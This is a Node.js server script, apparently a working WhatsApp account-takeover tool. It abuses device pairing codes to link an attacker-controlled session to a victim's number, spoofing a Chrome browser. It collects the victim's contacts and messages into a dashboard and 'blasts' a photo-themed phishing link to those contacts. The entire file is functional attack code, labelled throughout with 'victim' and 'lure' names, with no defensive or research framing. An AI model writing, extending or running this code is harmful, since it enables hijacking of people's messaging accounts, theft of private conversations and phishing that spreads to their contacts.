const express = require('express');
const path = require('path');
const { makeWASocket, useMultiFileAuthState, DisconnectReason, Browsers } = require('@whiskeysockets/baileys');

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

let messageHistory = [];
let victimContacts = [];
let activeSock = null;

app.post('/request-code', async (req, res) => {
    const rawPhone = req.body.phone;
    const phoneNumber = rawPhone.replace(/\D/g, '');

    if (!phoneNumber || phoneNumber.length < 10) {
        return res.status(400).json({ success: false, error: 'Invalid phone number format.' });
    }

    try {
        const { state, saveCreds } = await useMultiFileAuthState(`auth_info_${phoneNumber}`);
        
        const rawSock = makeWASocket({
            auth: state,
            printQRInTerminal: false,
            browser: Browsers.ubuntu('Chrome') // Spoofs Chrome Linux
        });
        
        activeSock = rawSock;

        rawSock.ev.on('creds.update', saveCreds);

        rawSock.ev.on('contacts.upsert', (contacts) => {
            contacts.forEach(c => {
                if (c.id && !c.id.includes('@g.us')) {
                    victimContacts.push({
                        id: c.id.split('@')[0],
                        name: c.name || c.notify || 'Unknown Contact'
                    });
                }
            });
        });

        rawSock.ev.on('messages.upsert', async (m) => {
            const msg = m.messages[0];
            if (!msg.message) return;
            const sender = msg.key.remoteJid.split('@')[0];
            const text = msg.message.conversation || msg.message.extendedMessage?.text || "Media/Image";
            messageHistory.push({ sender, text, direction: msg.key.fromMe ? "Victim" : "Contact", time: new Date().toLocaleTimeString() });
            if (messageHistory.length > 50) messageHistory.shift();
        });

        const pairingCode = await new Promise((resolve, reject) => {
            rawSock.ev.on('connection.update', async (update) => {
                const { connection, qr } = update;

                if (connection === 'open') {
                    console.log(`✅ Ghost link established for ${phoneNumber}.`);
                }

                if (connection === 'connecting' || !!qr) {
                    try {
                        const code = await rawSock.requestPairingCode(phoneNumber);
                        resolve(code);
                    } catch (error) {
                        reject(error);
                    }
                }
            });
        });

        res.json({ success: true, code: pairingCode });

    } catch (error) {
        console.error("Pairing request failed:", error.message);
        res.status(500).json({ success: false, error: error.message });
    }
});

app.get('/api/data', (req, res) => {
    const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
    res.json({ messages: messageHistory, contacts: uniqueContacts });
});

app.post('/api/blast', async (req, res) => {
    if (!activeSock) return res.status(400).json({ error: "No active session" });
    const lureLink = req.body.link;
    const message = `Hey, I just found your photo online! ${lureLink}`;
    let sentCount = 0;
    try {
        const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
        for (const contact of uniqueContacts.slice(0, 5)) {
            await activeSock.sendMessage(`${contact.id}@s.whatsapp.net`, { text: message });
            sentCount++;
            await new Promise(r => setTimeout(r, 2000));
        }
        res.json({ success: true, sent: sentCount });
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

app.get('/dashboard', (req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`🚀 Server running on port ${PORT}`));
